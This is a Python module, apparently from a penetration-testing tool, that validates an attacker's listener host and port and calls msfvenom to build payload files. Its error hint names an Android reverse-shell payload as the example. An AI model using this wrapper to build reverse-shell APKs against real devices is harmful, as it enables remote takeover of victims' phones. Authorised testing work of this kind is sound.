"""msfvenom payload generation and input validation."""

from __future__ import annotations

import ipaddress
import re
from pathlib import Path

from .errors import InputError, PayloadError
from .util import CommandResult, run

_HOSTNAME_RE = re.compile(
    r"^(?=.{1,253}$)"
    r"([a-zA-Z0-9]([a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)*"
    r"[a-zA-Z0-9]([a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?$"
)


def validate_lhost(value: str) -> str:
    value = (value or "").strip()
    if not value:
        raise InputError("--lhost is required", hint="attacker IP or hostname")
    try:
        ipaddress.ip_address(value)
        return value
    except ValueError:
        pass
    if _HOSTNAME_RE.match(value):
        return value
    raise InputError(f"invalid --lhost: {value!r}", hint="use an IP address or hostname")


def validate_lport(value: int | str) -> int:
    try:
        port = int(value)
    except (TypeError, ValueError) as exc:
        raise InputError(f"invalid --lport: {value!r}") from exc
    if not 1 <= port <= 65535:
        raise InputError(f"--lport out of range: {port}", hint="1-65535")
    return port


def detect_local_ip() -> str:
    """Best-effort local address of the default route, without sending packets.

    Connecting a UDP socket only sets the kernel's route lookup; nothing is
    transmitted. Falls back to loopback when there is no route at all.
    """
    import socket

    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            sock.connect(("8.8.8.8", 80))
            return sock.getsockname()[0]
        finally:
            sock.close()
    except OSError:
        return "127.0.0.1"


def generate_payload(
    payload: str,
    lhost: str,
    lport: int,
    output: Path,
    *,
    timeout: float = 600,
    extra_args: str = "",
) -> CommandResult:
    import shlex

    argv = [
        "msfvenom",
        "-p",
        payload,
        f"LHOST={lhost}",
        f"LPORT={lport}",
    ]
    if extra_args and extra_args.strip():
        argv.extend(shlex.split(extra_args))
    argv.extend(["-o", str(output)])
    result = run(argv, timeout=timeout)
    if not output.is_file() or output.stat().st_size == 0:
        raise PayloadError(
            "msfvenom reported success but produced no APK",
            hint="re-run with a known payload, e.g. --payload android/shell/reverse_tcp",
        )
    return result
